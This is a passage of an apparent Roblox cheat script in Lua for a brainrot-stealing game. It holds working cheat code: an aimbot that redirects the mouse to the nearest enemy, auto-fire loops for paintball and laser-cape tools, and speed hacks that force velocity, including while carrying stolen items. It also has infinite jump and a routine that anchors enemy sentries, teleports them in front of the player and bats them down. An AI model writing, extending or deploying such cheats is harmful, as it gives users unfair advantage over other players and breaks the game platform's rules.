		tbl2.antiGummyEnabled = st.antiGummy
		AntiGummy = st.antiGummy
		AntiFX.gummy = st.antiGummy
		saveCfg()
	end

	function setAntiBoogie(arg1)
		St.antiBoogie = arg1 and true or false
		local st = St
		tbl2.antiBoogieEnabled = st.antiBoogie
		AntiBoogie = st.antiBoogie
		AntiFX.boogie = st.antiBoogie
		saveCfg()
	end

	function setAntiPaint(arg1)
		St.antiPaint = arg1 and true or false
		local st = St
		tbl2.antiPaintEnabled = st.antiPaint
		ANTI_PAINTBALL_ALWAYS_ON = st.antiPaint
		AntiFX.paint = st.antiPaint
		saveCfg()
	end

	local flag10 = false
	aimOn = false
	local PlayerMouse
	local tbl6 = {}

	function getMouse()
		if PlayerMouse then
			return PlayerMouse
		end

		pcall(function()
			local Packages = ReplicatedStorage:FindFirstChild("Packages")
			if Packages then
				PlayerMouse = require(Packages:WaitForChild("PlayerMouse", 5))
			end
		end)
		return PlayerMouse
	end

	function bestEnemy()
		local Character = LP.Character
		local v1 = Character and Character:FindFirstChild("HumanoidRootPart")
		local CurrentCamera = workspace.CurrentCamera

		if not v1 or not CurrentCamera then
			return nil
		end

		local humanoidRootPart
		local huge = math.huge
		local Position = CurrentCamera.CFrame.Position
		local LookVector = CurrentCamera.CFrame.LookVector

		for _, player in ipairs(Players:GetPlayers()) do
			if player ~= LP and player.Character then
				local HumanoidRootPart = player.Character:FindFirstChild("HumanoidRootPart")
				local Humanoid = player.Character:FindFirstChildOfClass("Humanoid")

				if HumanoidRootPart and Humanoid and Humanoid.Health > 0 then
					local Magnitude = (HumanoidRootPart.Position - v1.Position).Magnitude
					if Magnitude <= 100 then
						local v2 = HumanoidRootPart.Position - Position
						if v2.Magnitude > 0.01 then
							local v3 =
								Magnitude
									+ (math.deg(
										math.acos(math.clamp(LookVector:Dot(v2.Unit), -1, 1))
									)
										> 200
										and 1000
										or 0)
							if v3 < huge then
								huge = v3
								humanoidRootPart = HumanoidRootPart
							end
						end
					end
				end
			end
		end

		return humanoidRootPart
	end

	function overrideMouse()
		if not flag10 and not aimOn then
			return
		end

		local v1 = getMouse()

		if not v1 then
			return
		end

		local v2 = bestEnemy()

		if v2 and v2.Parent then
			local v3 = v2.AssemblyLinearVelocity or Vector3.zero
			pcall(function()
				v1.Hit = CFrame.new(v2.Position + v3 * 0.1)
				v1.Target = v2
			end)
		end
	end

	function hookPaintTool(arg1)
		if tbl6[arg1] or not arg1 then
			return
		end

		local v1 = string.lower((arg1.Name or ""):gsub("%s+", ""))
		local v2 =
			not string.find(v1, "gun", 1, true)
				and (v1 == "lasercape"
					or v1 == "capalaser"
					or string.find(v1, "cape", 1, true) and string.find(v1, "laser", 1, true)
					or string.find(v1, "capa", 1, true) and string.find(v1, "laser", 1, true))

		if arg1.Name ~= "Paintball Gun" and not v2 then
			return
		end

		tbl6[arg1] = true
		arg1.Activated:Connect(overrideMouse)
		arg1.Equipped:Connect(function()
			task.wait(0.1)
			local v1 = getMouse()

			if v1 and (flag10 or aimOn) then
				local Button1Down = v1.Button1Down
				function v1.Button1Down(...)
					overrideMouse()
					if Button1Down then
						Button1Down(...)
					end
				end
			end
		end)
	end

	function watchPaintTools(arg1)
		if not arg1 then
			return
		end

		for _, child in ipairs(arg1:GetChildren()) do
			if child:IsA("Tool") then
				hookPaintTool(child)
			end
		end

		arg1.ChildAdded:Connect(function(child)
			task.wait(0.05)
			if child:IsA("Tool") then
				hookPaintTool(child)
			end
		end)
	end

	pcall(function()
		watchPaintTools(LP:FindFirstChild("Backpack"))

		if LP.Character then
			watchPaintTools(LP.Character)
		end

		LP.CharacterAdded:Connect(function(character)
			task.wait(0.2)
			local watchPaintToolsRef = watchPaintTools
			watchPaintToolsRef(character)
			watchPaintToolsRef(LP:FindFirstChild("Backpack"))
		end)
	end)

	local function func17()
		local Character = LocalPlayer.Character
		local v1 = Character and Character:FindFirstChildOfClass("Humanoid")

		if not Character or not v1 then
			return false
		end

		local childRef

		for _, child in ipairs(Character:GetChildren()) do
			if child:IsA("Tool") and string.find(string.lower(child.Name), "paintball") then
				childRef = child
				break
			end
		end

		if not childRef then
			for _, child1 in ipairs(LocalPlayer.Backpack:GetChildren()) do
				if child1:IsA("Tool") and string.find(string.lower(child1.Name), "paintball") then
					childRef = child1
					break
				end
			end
		end

		childRef =
			childRef
				or (Character:FindFirstChild("Paintball Gun")
					or LocalPlayer.Backpack
						and LocalPlayer.Backpack:FindFirstChild("Paintball Gun"))

		if not childRef then
			return false
		end

		if childRef.Parent ~= Character then
			v1:UnequipTools()
			task.wait()
			v1:EquipTool(childRef)
		end

		return childRef.Parent == Character
	end

	function syncPaintVisuals()
		pcall(function()
			if setSwitchVisual and spSwitch and spKnob then
				setSwitchVisual(spSwitch, spKnob, tbl2.spamPaintEnabled)
			end
			if setSwitchVisual and spvSwitch and spvKnob then
				setSwitchVisual(spvSwitch, spvKnob, tbl2.spamPaintEnabled)
			end
		end)
	end

	function esLaserCape(arg1)
		if not arg1 or not arg1:IsA("Tool") then
			return false
		end

		local v1 = string.lower((arg1.Name or ""):gsub("%s+", ""))

		if string.find(v1, "gun", 1, true) then
			return false
		end

		if v1 == "lasercape" or v1 == "capalaser" or v1 == "lasercapa" then
			return true
		end

		if string.find(v1, "cape", 1, true) and string.find(v1, "laser", 1, true) then
			return true
		end

		if string.find(v1, "capa", 1, true) and string.find(v1, "laser", 1, true) then
			return true
		end

		return false
	end

	spamConn = nil

	function startSpamLoop()
		if spamConn then
			return
		end
		spamConn = RS.Heartbeat:Connect(function()
			local Character = LP.Character

			if not Character then
				return
			end

			local Tool = Character:FindFirstChildOfClass("Tool")

			if not Tool then
				return
			end

			if St.spamLaser and esLaserCape(Tool) then
				if aimOn then
					overrideMouse()
				end
				pcall(function()
					Tool:Activate()
				end)
			elseif
				St.spamPaint and string.find(string.lower(Tool.Name or ""), "paintball", 1, true)
			then
				if flag10 then
					overrideMouse()
				end
				pcall(function()
					Tool:Activate()
				end)
			end
		end)
	end

	function stopSpamLoopIfIdle()
		if not St.spamLaser and not St.spamPaint then
			if spamConn then
				pcall(function()
					spamConn:Disconnect()
				end)
				spamConn = nil
			end
		end
	end

	local function func18()
		local Character = LocalPlayer.Character
		local v1 = Character and Character:FindFirstChildOfClass("Humanoid")

		if not Character or not v1 then
			return false
		end

		local function func(arg1)
			if not arg1 then
				return
			end
			for _, descendant in ipairs(arg1:GetDescendants()) do
				if esLaserCape(descendant) then
					return descendant
				end
			end
		end

		local v2 = func(Character) or func(LocalPlayer:FindFirstChild("Backpack"))

		if not v2 then
			return false
		end

		if v2.Parent ~= Character then
			pcall(function()
				v1:UnequipTools()
			end)
			task.wait()
			pcall(function()
				v1:EquipTool(v2)
			end)
		end

		return v2.Parent == Character
	end

	function syncLaserVisuals()
		pcall(function()
			if setSwitchVisual and slSwitch and slKnob then
				setSwitchVisual(slSwitch, slKnob, tbl2.spamLaserEnabled)
			end
			if setSwitchVisual and slvSwitch and slvKnob then
				setSwitchVisual(slvSwitch, slvKnob, tbl2.spamLaserEnabled)
			end
		end)
	end

	function setSpamLaser(arg1)
		St.spamLaser = arg1 and true or false
		local st = St
		tbl2.spamLaserEnabled = st.spamLaser
		tbl2.spamLaserViewEnabled = st.spamLaser
		aimOn = st.spamLaser and true or false

		if St.spamLaser then
			task.spawn(func18)
			startSpamLoop()
		else
			stopSpamLoopIfIdle()
		end

		syncLaserVisuals()
		saveCfg()
	end

	function setSpamPaint(arg1)
		St.spamPaint = arg1 and true or false
		local st = St
		tbl2.spamPaintEnabled = st.spamPaint
		tbl2.spamPaitballEnabled = st.spamPaint
		flag10 = st.spamPaint and true or false

		if St.spamPaint then
			task.spawn(func17)
			startSpamLoop()
		else
			stopSpamLoopIfIdle()
		end

		syncPaintVisuals()
		saveCfg()
	end

	function hookSpamUnequip(arg1)
		if not arg1 then
			return
		end
		arg1.ChildRemoved:Connect(function(child)
			if not child then
				return
			end

			if St.spamLaser and esLaserCape(child) then
				setSpamLaser(false)
			end

			if
				St.spamPaint and string.find(string.lower(child.Name or ""), "paintball", 1, true)
			then
				setSpamPaint(false)
			end
		end)
	end

	if LocalPlayer.Character then
		hookSpamUnequip(LocalPlayer.Character)
	end

	LocalPlayer.CharacterAdded:Connect(function(character)
		task.wait(0.1)
		hookSpamUnequip(character)
	end)
	fovConn = nil

	function applyFOV()
		if fovConn then
			pcall(function()
				fovConn:Disconnect()
			end)
			fovConn = nil
		end

		if not tbl2.fovEnabled then
			return
		end

		fovConn = RunService.RenderStepped:Connect(function()
			local CurrentCamera = workspace.CurrentCamera
			if CurrentCamera then
				CurrentCamera.FieldOfView = tbl2.fovValue
			end
		end)
	end

	function setNormalSpeedOn(arg1)
		tbl2.normalSpeedEnabled = arg1 and true or false
		func16()
	end

	function setCarrySpeedOn(arg1)
		tbl2.carrySpeedEnabled = arg1 and true or false
		func16()
	end

	function setFovOn(arg1)
		tbl2.fovEnabled = arg1 and true or false
		applyFOV()
		func16()
	end

	function applyVel(arg1, assemblyLinearVelocity)
		if not arg1 or not arg1.Parent then
			return
		end

		local AssemblyMass = arg1.AssemblyMass

		if AssemblyMass and AssemblyMass > 0 then
			arg1:ApplyImpulse((assemblyLinearVelocity - arg1.AssemblyLinearVelocity) * AssemblyMass)
		else
			arg1.AssemblyLinearVelocity = assemblyLinearVelocity
		end
	end

	function isCarryName(arg1)
		local v1 = tostring(arg1 or ""):lower()
		return
			v1:find("brainrot")
				or v1:find("animal")
				or v1:find("carry")
				or v1:find("grab")
				or v1:find("steal")
				or v1:find("hold")
	end

	function isIgnoredCarryTool(arg1)
		local v1 = tostring(arg1 or ""):lower()
		return
			v1:find("bat")
				or v1:find("slap")
				or v1:find("medusa")
				or v1:find("head")
				or v1:find("stone")
	end

	function isCarryingBrainrot(arg1)
		if not arg1 then
			return false
		end

		for _, v1 in
			ipairs({"Carrying", "IsCarrying", "Grabbed", "Holding", "StealHold", "HasGrab"})
		do
			local v2 = arg1:FindFirstChild(v1, true)
			if v2 then
				if v2:IsA("BoolValue") and v2.Value then
					return true
				end

				if v2:IsA("ObjectValue") and v2.Value then
					return true
				end

				if v2:IsA("StringValue") and v2.Value ~= "" then
					return true
				end
			end
		end

		for _, child in ipairs(arg1:GetChildren()) do
			if child:IsA("Model") and child:FindFirstChildWhichIsA("BasePart", true) then
				if
					child:FindFirstChildOfClass("Humanoid")
						and child:FindFirstChild("HumanoidRootPart")
				then
					return true
				end
				if isCarryName(child.Name) then
					return true
				end
			end
		end

		return false
	end

	_wasCarryingAnimal = nil
	_carryCache = false
	_carryCacheT = 0

	function speedSystemOn()
		return tbl2.normalSpeedEnabled == true or tbl2.carrySpeedEnabled == true
	end

	function syncCarryVisuals(arg1)
		local v1 = arg1 and true or false

		if v1 then
			if tbl2.normalSpeedEnabled then
				tbl2.carrySpeedEnabled = true
				tbl2.normalSpeedEnabled = false
				local setSwitchVisualRef = setSwitchVisual
				setSwitchVisualRef(nsSwitch, nsKnob, false)
				setSwitchVisualRef(carrySwitch, carryKnob, true)
			end
		elseif _wasCarryingAnimal then
			tbl2.carrySpeedEnabled = false
			tbl2.normalSpeedEnabled = true
			local setSwitchVisualRef1 = setSwitchVisual
			setSwitchVisualRef1(carrySwitch, carryKnob, false)
			setSwitchVisualRef1(nsSwitch, nsKnob, true)
		end

		_wasCarryingAnimal = v1
	end

	function getActiveMoveSpeed()
		if not speedSystemOn() then
			return nil
		end

		local v1 = tick()

		if v1 - _carryCacheT > 0.15 then
			_carryCacheT = v1
			_carryCache =
				isCarryingBrainrot(LocalPlayer.Character)
					or LocalPlayer:GetAttribute("Stealing") == true
		end

		if _carryCache then
			syncCarryVisuals(true)
			return tbl2.carrySpeedValue
		end

		syncCarryVisuals(false)

		if tbl2.carrySpeedEnabled then
			return tbl2.carrySpeedValue
		end

		return tbl2.normalSpeedValue
	end

	lastMoveDir = Vector3.new(0, 0, 0)
	local tbl7 = {}
	tbl7[Enum.KeyCode.W] = true
	tbl7[Enum.KeyCode.A] = true
	tbl7[Enum.KeyCode.S] = true
	tbl7[Enum.KeyCode.D] = true
	tbl7[Enum.KeyCode.Up] = true
	tbl7[Enum.KeyCode.Down] = true
	tbl7[Enum.KeyCode.Left] = true
	tbl7[Enum.KeyCode.Right] = true
	MOVE_KEYS = tbl7
	RunService.RenderStepped:Connect(function()
		local v1 = getActiveMoveSpeed()

		if not v1 then
			return
		end

		local Character = LocalPlayer.Character

		if not Character then
			return
		end

		local Humanoid = Character:FindFirstChildOfClass("Humanoid")
		local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

		if not Humanoid or not HumanoidRootPart then
			return
		end

		local State = Humanoid:GetState()

		if
			State == Enum.HumanoidStateType.Physics
				or State == Enum.HumanoidStateType.Ragdoll
				or State == Enum.HumanoidStateType.FallingDown
		then
			lastMoveDir = Vector3.new(0, 0, 0)
			return
		end

		if Humanoid.WalkSpeed ~= v1 then
			Humanoid.WalkSpeed = v1
		end

		local MoveDirection = Humanoid.MoveDirection

		if MoveDirection.Magnitude > 0 then
			lastMoveDir = MoveDirection
			applyVel(
				HumanoidRootPart,
				Vector3.new(
					MoveDirection.X * v1,
					HumanoidRootPart.AssemblyLinearVelocity.Y,
					MoveDirection.Z * v1
				)
			)
		elseif lastMoveDir.Magnitude > 0 then
			local flag = false

			for k in pairs(MOVE_KEYS) do
				if UserInputService:IsKeyDown(k) then
					flag = true
					break
				end
			end

			if flag then
				applyVel(
					HumanoidRootPart,
					Vector3.new(
						lastMoveDir.X * v1,
						HumanoidRootPart.AssemblyLinearVelocity.Y,
						lastMoveDir.Z * v1
					)
				)
			end
		end
	end)
	InfJumpState = {enabled = false, mode = "hold", jumpHeld = false}
	_holdInfJumpConn = nil

	function stopHoldInfJump()
		if _holdInfJumpConn then
			pcall(function()
				_holdInfJumpConn:Disconnect()
			end)
			_holdInfJumpConn = nil
		end
	end

	function startHoldInfJump()
		stopHoldInfJump()
		_holdInfJumpConn = RunService.Heartbeat:Connect(function()
			if not InfJumpState.enabled then
				return
			end

			local Character = LocalPlayer.Character

			if not Character then
				return
			end

			local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
			local Humanoid = Character:FindFirstChildOfClass("Humanoid")

			if not HumanoidRootPart or not Humanoid then
				return
			end

			local v1

			if InfJumpState.mode == "manual" then
				v1 = InfJumpState.jumpHeld == true
			else
				v1 = UserInputService:IsKeyDown(Enum.KeyCode.Space) or InfJumpState.jumpHeld == true
			end

			local Velocity = HumanoidRootPart.Velocity
			pcall(function()
				local AssemblyLinearVelocity = HumanoidRootPart.AssemblyLinearVelocity
				if AssemblyLinearVelocity then
					Velocity = AssemblyLinearVelocity
				end
			end)

			if v1 and Velocity.Y < 35 then
				local vector3 = Vector3.new(Velocity.X, 55, Velocity.Z)
				pcall(function()
					HumanoidRootPart.Velocity = vector3
				end)
				pcall(function()
					HumanoidRootPart.AssemblyLinearVelocity = vector3
				end)
			end

			if Velocity.Y < -120 then
				local vector31 = Vector3.new(Velocity.X, -120, Velocity.Z)
				pcall(function()
					HumanoidRootPart.Velocity = vector31
				end)
				pcall(function()
					HumanoidRootPart.AssemblyLinearVelocity = vector31
				end)
			end
		end)
	end

	function startInfJump()
		local infJumpState = InfJumpState
		infJumpState.enabled = true
		infJumpState.mode = tbl2.infJumpMode or "hold"
		startHoldInfJump()
	end

	function stopInfJump()
		local infJumpState = InfJumpState
		infJumpState.enabled = false
		infJumpState.jumpHeld = false
		stopHoldInfJump()
	end

	function setInfJump(arg1)
		tbl2.infJumpEnabled = arg1 and true or false

		if tbl2.infJumpEnabled then
			startInfJump()
		else
			stopInfJump()
		end

		func16()
	end

	function setInfJumpMode(infJumpMode)
		tbl2.infJumpMode = infJumpMode
		InfJumpState.mode = infJumpMode
		tbl2.infJumpEnabled = true
		startInfJump()
		pcall(updateJumpButtons)
		func16()
	end

	if not _G._XYRONJumpHook then
		_G._XYRONJumpHook = true
		task.spawn(function()
			local PlayerGui = LocalPlayer:WaitForChild("PlayerGui", 15)

			if not PlayerGui then
				return
			end

			local function func(arg1)
				if
					arg1:IsA("GuiButton")
						and arg1.Name == "JumpButton"
						and not arg1:GetAttribute("XYRONInfJumpHooked")
				then
					arg1:SetAttribute("XYRONInfJumpHooked", true)
					arg1.MouseButton1Down:Connect(function()
						if InfJumpState.enabled then
							InfJumpState.jumpHeld = true
						end
					end)
					arg1.MouseButton1Up:Connect(function()
						InfJumpState.jumpHeld = false
					end)
				end
			end

			for _, descendant in ipairs(PlayerGui:GetDescendants()) do
				func(descendant)
			end

			PlayerGui.DescendantAdded:Connect(func)
		end)
		UserInputService.JumpRequest:Connect(function()
			if not InfJumpState.enabled then
				return
			end

			if InfJumpState.mode ~= "manual" then
				return
			end

			InfJumpState.jumpHeld = true
			task.delay(
				0.12,
				function()
					InfJumpState.jumpHeld = false
				end
			)
		end)
		UserInputService.InputEnded:Connect(function(input)
			if input.KeyCode == Enum.KeyCode.Space then
				InfJumpState.jumpHeld = false
			end
		end)
	end

	GTurret = {AutoDestroyTurret = false}
	turretBusy = setmetatable({}, {__mode = "k"})
	turretQueued = setmetatable({}, {__mode = "k"})
	turretCD = setmetatable({}, {__mode = "k"})
	activeTurretAtk = 0

	function isEnemyTurret(arg1)
		if not arg1 or not arg1:IsA("BasePart") then
			return false
		end

		local Name = arg1.Name
		local v1 = arg1.Name:lower()
		local v2 =
			Name:match("^Sentry_(%d+)$")
				or Name:match("^sentry_(%d+)$")
				or (Name:match("^CandySentry_(%d+)$")
					or Name:match("^Candy_Sentry_(%d+)$")
					or Name:match("^candy_sentry_(%d+)$")
					or v1:match("^candy[_%-]?sentry_(%d+)$"))

		if not v2 and v1:find("candy") and v1:find("sentry") then
			v2 = Name:match("(%d+)$")
		end

		v2 = v2 or Name:match("^[Tt]urret_(%d+)$")

		if not v2 and v1:find("sentry") then
			v2 = Name:match("(%d+)$")
		end

		return v2 ~= nil and tostring(v2) ~= tostring(LocalPlayer.UserId)
	end

	function setTurretNoClip(arg1)
		if not isEnemyTurret(arg1) then
			return
		end
		pcall(function()
			arg1.CanCollide = false
			arg1.Anchored = true
			arg1.AssemblyLinearVelocity = Vector3.zero
			arg1.AssemblyAngularVelocity = Vector3.zero
		end)
	end

	function getTurretTimeLabel(arg1)
		if not arg1 or not arg1.Parent then
			return nil
		end

		local SetupFrame = arg1:FindFirstChild("SetupFrame")
		local v1 = SetupFrame and SetupFrame:FindFirstChild("MainFrame")
		local v2 = v1 and v1:FindFirstChild("Time")

		if v2 and v2:IsA("TextLabel") then
			return v2
		end

		for _, descendant in ipairs(arg1:GetDescendants()) do
			if descendant:IsA("TextLabel") then
				local v3 = descendant.Name:lower()
				if v3 == "time" or v3 == "timer" or v3 == "countdown" then
					return descendant
				end
			end
		end

		return nil
	end

	function shouldAttackTurret(arg1)
		if LocalPlayer:GetAttribute("Stealing") ~= nil then
			return false
		end

		if not isEnemyTurret(arg1) then
			return false
		end

		setTurretNoClip(arg1)
		local v1 = getTurretTimeLabel(arg1)

		if v1 then
			local ok, result = pcall(function()
				return v1.Text
			end)

			if not ok then
				return false
			end

			local v2 = tostring(result or ""):gsub("^%s+", ""):gsub("%s+$", "")

			if v2 == "" then
				return false
			end

			if string.find(v2, "^%d+%s*[sS]!?$") or string.find(v2, "^%d+$") then
				return true
			end

			return false
		end

		return true
	end

	function bringTurretInFront(arg1, arg2)
		if not arg1 or not arg2 then
			return
		end

		local LookVector = arg2.CFrame.LookVector
		local v1 = arg2.Position + LookVector * 2.8 + Vector3.new(0, 1.15, 0)
		pcall(function()
			arg1.AssemblyLinearVelocity = Vector3.zero
			arg1.CFrame = CFrame.lookAt(v1, v1 + LookVector)
		end)
	end

	function findBat()
		local Character = LocalPlayer.Character

		if not Character then
			return nil
		end

		local v1 = Character:FindFirstChild("Bat") or LocalPlayer.Backpack:FindFirstChild("Bat")

		if v1 then
			return v1
		end

		for _, child in ipairs(Character:GetChildren()) do
			if child:IsA("Tool") and child.Name:lower():find("bat") then
				return child
			end
		end

		for _, child1 in ipairs(LocalPlayer.Backpack:GetChildren()) do
			if child1:IsA("Tool") and child1.Name:lower():find("bat") then
				return child1
			end
		end

		return nil
	end

	function ensureBat(arg1, arg2)
		local Tool = arg2:FindFirstChildOfClass("Tool")

		if Tool and (Tool.Name == "Bat" or Tool.Name:lower():find("bat")) then
			return Tool
		end

		local v1 = findBat()

		if not v1 then
			return nil
		end

		pcall(function()
			arg1:EquipTool(v1)
		end)
		return arg2:FindFirstChild("Bat") or v1
	end

	function attackTurret(arg1)
		local v1 = os.clock()

		if turretBusy[arg1] or turretQueued[arg1] then
			return
		end

		if activeTurretAtk >= 2 then
			return
		end

		if not shouldAttackTurret(arg1) then
			return
		end

		if (turretCD[arg1] or 0) > v1 then
			return
		end

		turretQueued[arg1] = true
		turretCD[arg1] = v1 + 0.15
		task.spawn(function()
			turretQueued[arg1] = nil

			if activeTurretAtk >= 2 or turretBusy[arg1] or not shouldAttackTurret(arg1) then
				return
			end

			activeTurretAtk = activeTurretAtk + 1
			turretBusy[arg1] = true
			pcall(function()
				local num = 0
				local flag = false

				while num < 18 and GTurret.AutoDestroyTurret do
					if arg1 and arg1.Parent and shouldAttackTurret(arg1) then
						local Character = LocalPlayer.Character
						local v1 = Character and Character:FindFirstChild("HumanoidRootPart")
						local v2 = Character and Character:FindFirstChildOfClass("Humanoid")

						if v1 and v2 and not (v2.Health <= 0) then
							local ok, result = pcall(function()
								return (arg1.Position - v1.Position).Magnitude
							end)
							if not (ok and result > 250) then
								setTurretNoClip(arg1)
								bringTurretInFront(arg1, v1)
								local v3

								if flag then
									v3 = Character:FindFirstChild("Bat") or findBat()
									local Tool = Character:FindFirstChildOfClass("Tool")

									if
										Tool
											and Tool.Name ~= "Bat"
											and not Tool.Name:lower():find("bat")
									then
										break
									end
								else
									v3 = ensureBat(v2, Character)
									flag = v3 ~= nil
								end

								if v3 then
									pcall(function()
										v3:Activate()
									end)
								end

								num = num + 1
								task.wait(0.045)
								continue
							end
						end
					end
					break
				end
			end)
			turretBusy[arg1] = nil
			activeTurretAtk = math.max(0, activeTurretAtk - 1)
		end)
	end

	turretCache = {}
	turretAddedConn = nil
	turretRemovedConn = nil

	function isSentryName(arg1)
		if not arg1 or not arg1:IsA("BasePart") then
			return false
		end

		local v1 = arg1.Name:lower()
		return v1:find("sentry") ~= nil or v1:find("turret") ~= nil
	end

	function addTurretToCache(arg1)
		if not isEnemyTurret(arg1) then
			return
		end

		turretCache[arg1] = true
		setTurretNoClip(arg1)
	end

	function fillTurretCache()
		turretCache = {}
		for _, descendant in ipairs(workspace:GetDescendants()) do
			if isSentryName(descendant) then
				addTurretToCache(descendant)
			end
		end
	end

	function startTurretWatch()
		if turretAddedConn then
			return
		end

		fillTurretCache()
		turretAddedConn = workspace.DescendantAdded:Connect(function(descendant)
			if not isSentryName(descendant) then
				return
			end

			addTurretToCache(descendant)

			if GTurret.AutoDestroyTurret and shouldAttackTurret(descendant) then
				task.defer(attackTurret, descendant)
			end
		end)
		turretRemovedConn = workspace.DescendantRemoving:Connect(function(descendant)
			if turretCache[descendant] then
				turretCache[descendant] = nil
			end
		end)
	end

	function stopTurretWatch()
		if turretAddedConn then
			turretAddedConn:Disconnect()
			turretAddedConn = nil
		end

		if turretRemovedConn then
			turretRemovedConn:Disconnect()
			turretRemovedConn = nil
		end

		turretCache = {}
	end

	task.spawn(function()
		while true do
			if GTurret.AutoDestroyTurret then
				local tbl = {}
				local turretCacheRef = turretCache
				local v1, v2, v3 = pairs(turretCacheRef)
				turretCacheRef = v2
				local v4 = v1(turretCacheRef, v3)
				local v5 = v4

				if v4 ~= nil then
					repeat
						if not v4.Parent then
							turretCache[v4] = nil
						elseif shouldAttackTurret(v4) and not turretBusy[v4] then
							table.insert(tbl, v4)
						end

						v4 = v1(turretCacheRef, v5)
						v5 = v4
					until v4 == nil
				end

				turretCacheRef = LocalPlayer
				local Character = turretCacheRef.Character
				turretCacheRef = Character

				if turretCacheRef then
					turretCacheRef = Character.FindFirstChild
					turretCacheRef = turretCacheRef(Character, "HumanoidRootPart")
				end

				if turretCacheRef and #tbl > 0 then
					table.sort(
						tbl,
						function(a, b)
							return
								(a.Position - turretCacheRef.Position).Magnitude
									< (b.Position - turretCacheRef.Position).Magnitude
						end
					)
					for i = 1, math.min(2, #tbl) do
						attackTurret(tbl[i])
					end
				end

				task.wait(0.5)
			else
				task.wait(5)
			end
		end
	end)

	function setDestroySentry(arg1)
		tbl2.destroySentry = arg1 and true or false
		GTurret.AutoDestroyTurret = tbl2.destroySentry

		if tbl2.destroySentry then
			startTurretWatch()
		else
			stopTurretWatch()
		end

		func16()
	end

	function func19(anchored)
		local Character = LocalPlayer.Character

		if not Character then
			return
		end

		local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

		if not HumanoidRootPart then
			return
		end

		HumanoidRootPart.Anchored = anchored
		HumanoidRootPart.AssemblyLinearVelocity = Vector3.zero
		HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero
	end

	webRopeCache = {}

	function collectWebRopes()
		webRopeCache = {}

		local function func(arg1)
			if arg1 and arg1:IsA("RopeConstraint") then
				local v1 = arg1.Name:lower()
				if v1:find("web") or v1:find("slinger") or v1:find("hand") then
					webRopeCache[arg1] = true
				end
			end
		end

		local function func1(arg1)
			if not arg1 then
				return
			end
			for _, descendant in ipairs(arg1:GetDescendants()) do
				func(descendant)
			end
		end

		for _, child in ipairs(workspace:GetChildren()) do
			func(child)
		end

		func1(LocalPlayer.Character)
		local Backpack = LocalPlayer:FindFirstChild("Backpack")

		if Backpack then
			func1(Backpack:FindFirstChild("Web Slinger"))
		end

		if LocalPlayer.Character then
			func1(LocalPlayer.Character:FindFirstChild("Web Slinger"))
		end

		for _, player in ipairs(Players:GetPlayers()) do
			if player ~= LocalPlayer and player.Character then
				func1(player.Character)
			end
		end
	end

	function func20()
		v77 = nil

		for k in pairs(webRopeCache) do
			if not k.Parent then
				webRopeCache[k] = nil
			elseif
				k:IsA("RopeConstraint")
					and (k.Name:lower():find("web")
						or k.Name:find("slinger")
						or k.Name:find("hand"))
			then
				local Attachment0 = k.Attachment0
				local Attachment1 = k.Attachment1

				if Attachment0 and Attachment1 and Attachment0.Parent and Attachment1.Parent then
					local Parent = Attachment1.Parent.Parent

					if Attachment0.Parent.Parent == LocalPlayer.Character then
						v77 = Attachment1.Parent
						break
					end

					if Parent == LocalPlayer.Character then
						v77 = Attachment0.Parent
						break
					end
				end
			end
		end

		return v77
	end

	function func21()
		local Character = LocalPlayer.Character
		local Backpack = LocalPlayer:FindFirstChild("Backpack")

		if not Character or not Backpack then
			return
		end

		local WebSlinger = Character:FindFirstChild("Web Slinger")

		if WebSlinger then
			WebSlinger.Parent = Backpack
		end
	end

	function func22()
		local Character = LocalPlayer.Character
		local v1 = Character and Character:FindFirstChildOfClass("Humanoid")

		if not Character or not v1 then
			return false
		end

		local v2 = tbl1[num]
		local childRef

		for _, child in ipairs(Character:GetChildren()) do
			if child:IsA("Tool") and string.find(string.lower(child.Name), string.lower(v2)) then
				childRef = child
				break
			end
		end

		if not childRef then
			for _, child1 in ipairs(LocalPlayer.Backpack:GetChildren()) do
				if
					child1:IsA("Tool") and string.find(string.lower(child1.Name), string.lower(v2))
				then
					childRef = child1
					break
				end
			end
		end

		if not childRef then
			for _, v3 in
				ipairs(
					{
						"Flying Carpet",
						"Cupid's Wings",
						"Waverider",
						"Witch's Broom",
						"Santa's Sleigh"
					}
				)
			do
				local v4 = Character:FindFirstChild(v3) or LocalPlayer.Backpack:FindFirstChild(v3)
				childRef = v4

				if v4 then
					break
				end
			end
		end

		if not childRef then
			return false
		end

		if childRef.Parent ~= Character then
			v1:UnequipTools()
			task.wait()
			v1:EquipTool(childRef)
		end

		return childRef.Parent == Character
	end

	local tbl8 = {["structure base home"] = true, Wall = true, Floor = true, Roof = true}

	local tbl9 = {
		DeliveryHitbox = true,
		StealHitbox = true,
		LaserHitbox = true,
		AnimalTarget = true,
		Multiplier = true,
		Laser = true,
		Hitbox = true,
		Spawn = true,
		MainRoot = true,
		SecondFloor = true,
		ThirdFloor = true,
		Slope = true
	}

	local tbl10 = {
		Vector3.new(1, 0, 0),
		Vector3.new(-1, 0, 0),
		Vector3.new(0, 0, 1),
		Vector3.new(0, 0, -1)
	}

	local function func23(arg1)
		if not arg1 then
			return false
		end

		if tbl9[arg1.Name] then
			return false
		end

		if arg1.CanCollide then
			return true
		end

		if tbl8[arg1.Name] then
			return true
		end

		local Size = arg1.Size

		if Size and math.max(Size.X * Size.Y, Size.X * Size.Z, Size.Y * Size.Z) > 150 then
			return true
		end

		return false
	end

	local function func24(arg1, arg2)
		local raycastParams = RaycastParams.new()
		raycastParams.FilterType = Enum.RaycastFilterType.Exclude
		raycastParams.IgnoreWater = true
		local tbl = {}

		for _, player in ipairs(Players:GetPlayers()) do
			if player.Character then
				tbl[#tbl + 1] = player.Character
			end
		end

		for _ = 1, 16 do
			raycastParams.FilterDescendantsInstances = tbl
			local v1 = arg2 - arg1

			if v1.Magnitude < 0.05 then
				return nil
			end

			local v2 = workspace:Raycast(arg1, v1, raycastParams)

			if not v2 then
				return nil
			end

			if func23(v2.Instance) then
				return v2
			end

			tbl[#tbl + 1] = v2.Instance
			arg1 = v2.Position + v1.Unit * 0.3
		end

		return nil
	end

	local function func25(arg1, arg2)
		return func24(arg1, arg2) == nil
	end

	local function func26(arg1, arg2)
		if not func25(arg1, arg2) then
			return false
		end

		local vector3 = Vector3.new(arg2.X - arg1.X, 0, arg2.Z - arg1.Z)

		if vector3.Magnitude < 0.1 then
			return true
		end

		local v1 = Vector3.new(-vector3.Z, 0, vector3.X).Unit * 12
